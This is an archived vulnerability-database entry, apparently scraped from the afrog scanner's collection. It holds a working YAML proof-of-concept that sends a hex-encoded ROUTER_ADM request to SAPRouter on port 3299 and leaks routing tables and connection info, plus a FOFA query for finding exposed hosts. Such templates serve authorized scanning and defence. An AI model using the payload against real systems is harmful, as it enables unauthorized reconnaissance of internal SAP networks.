---
title: 'sap-router-info-leak: SAPRouter - Routing information leak'
cve: ''
severity: 高危
type: ''
vendor: ''
product: SAPRouter
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sap-router-info-leak.yaml
biupoc_url: https://poc.biu.life/ti/YNFIrh4ePNXxnaDdTwVMaf8EweV8d2f2gPNTC8vdSy_Yc64VfmRah6uJ3yu5Rd6laxkLu44B1c3CC84f6i7zBb-hhcPkJiol
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/network/misconfig/sap-router-info-leak.yaml
- https://hacktricks.wiki/en/network-services-pentesting/3299-pentesting-saprouter.html
- https://www.rapid7.com/blog/post/2014/01/09/piercing-saprouter-with-metasploit/
- https://redrays.io/blog/potential-information-disclosure-relating-to-saprouter-sap-security-note-1663732/
- https://www.layersevensecurity.com/securing-the-saprouter-from-remote-attacks/
- https://sec-consult.com/vulnerability-lab/advisory/improper-access-control-in-sap-saprouter/
- https://nvd.nist.gov/vuln/detail/CVE-2022-27668
- https://angelica.gitbook.io/hacktricks/network-services-pentesting/3299-pentesting-saprouter
- https://www.verylazytech.com/saprouter-port-3299
- https://github.com/projectdiscovery/nuclei-templates/issues/5648
---

# sap-router-info-leak: SAPRouter - Routing information leak

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YNFIrh4ePNXxnaDdTwVMaf8EweV8d2f2gPNTC8vdSy_Yc64VfmRah6uJ3yu5Rd6laxkLu44B1c3CC84f6i7zBb-hhcPkJiol) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：SAPRouter
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SAPRouter contains an information leakage vulnerability.fofa: protocol="sap-router"

## PoC

```yaml
id: sap-router-info-leak

info:
  name: SAPRouter - Routing information leak
  author: randomstr1ng
  severity: critical
  description: |
    SAPRouter contains an information leakage vulnerability.
    fofa: protocol="sap-router"
  reference:
    - https://securityforeveryone.com/tools/saprouter-routing-information-leakage-vulnerability-scanner
    - https://support.sap.com/en/tools/connectivity-tools/saprouter.html
  tags: network,sap
  created: 2022/03/21

set:
  hostname: request.url.host
  host: request.url.domain
rules:
  r0:
    request:
      type: tcp
      host: "{{hostname}}"
      data: "00000022524f555445525f41444d002802000000000000000000000000000000000000000000"
      data-type: hex
      read-size: 2048
    expression: response.raw.bcontains(b'Routtab') && response.raw.bcontains(b'Working directory') && response.raw.bcontains(b'SAProuter Connection Table')
  r1:
    request:
      type: tcp
      host: "{{host}}:3299"
      data: "00000022524f555445525f41444d002802000000000000000000000000000000000000000000"
      data-type: hex
      read-size: 2048
    expression: response.raw.bcontains(b'Routtab') && response.raw.bcontains(b'Working directory') && response.raw.bcontains(b'SAProuter Connection Table')
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_sap-router-info-leak-saprouter-routing-information-leak.yaml`](../../pocs/2025/2025_sap-router-info-leak-saprouter-routing-information-leak.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sap-router-info-leak.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/network/misconfig/sap-router-info-leak.yaml
- https://hacktricks.wiki/en/network-services-pentesting/3299-pentesting-saprouter.html
- https://www.rapid7.com/blog/post/2014/01/09/piercing-saprouter-with-metasploit/
- https://redrays.io/blog/potential-information-disclosure-relating-to-saprouter-sap-security-note-1663732/
- https://www.layersevensecurity.com/securing-the-saprouter-from-remote-attacks/
- https://sec-consult.com/vulnerability-lab/advisory/improper-access-control-in-sap-saprouter/
- https://nvd.nist.gov/vuln/detail/CVE-2022-27668
- https://angelica.gitbook.io/hacktricks/network-services-pentesting/3299-pentesting-saprouter
- https://www.verylazytech.com/saprouter-port-3299
- https://github.com/projectdiscovery/nuclei-templates/issues/5648
